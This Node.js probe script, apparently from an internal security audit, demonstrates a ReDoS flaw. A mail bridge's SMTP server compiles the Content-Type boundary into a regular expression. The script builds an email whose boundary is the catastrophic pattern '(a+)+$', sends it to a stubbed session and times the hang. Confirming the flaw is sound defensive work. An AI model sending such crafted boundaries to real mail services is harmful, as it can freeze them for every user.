'use strict';

// E-024 ön kanıtı — ReDoS: boundary regex olarak derleniyor.
//
// extractTextHtml, Content-Type'taki boundary'yi doğrudan
// new RegExp(boundary + '(?:--)?') içine koyuyor. Boundary saldırganın
// gönderdiği başlıktan gelir; "(a+)+$" gibi bir desen uzun gövdede geri
// izlemeyi patlatır. Node tek iş parçacıklı olduğu için TÜM köprü donar.
//
// Bu betik ayrı süreçte çalıştırılmalı: kilitlenirse timeout ile ölçülür.
// Kullanım: timeout 10 node scratch/probe-redos.js

const path = require('node:path');
const { SmtpSession } = require(path.join(__dirname, '../mail-bridge/src/smtp-server.js'));

const boundary = '(a+)+$';
const filler = '--' + 'a'.repeat(32) + '!\r\n';
const raw = `From: a@b.c\r\nTo: d@e.f\r\nSubject: t\r\n`
	+ `Content-Type: multipart/mixed; boundary="${boundary}"\r\n\r\n${filler.repeat(24)}`;

const socket = {
	destroyed: false, on() {}, write() { return true; },
	end() {}, destroy() {}, setTimeout() { return this; }, setEncoding() {},
};
const s = new SmtpSession(socket, { cloudMailUrl: 'http://x', maxSyncEmails: 10 });
s.client.token = 'tok';
s.account = { accountId: 1 };
s.client.request = async () => ({ emailId: 1 });
s.client.findByMessageId = async () => null;

const t0 = Date.now();
s.handleData(raw, { rcptTo: ['d@e.f'] })
	.then(() => console.log('elapsed_ms=' + (Date.now() - t0)))
	.catch(err => console.log('err=' + err.message));
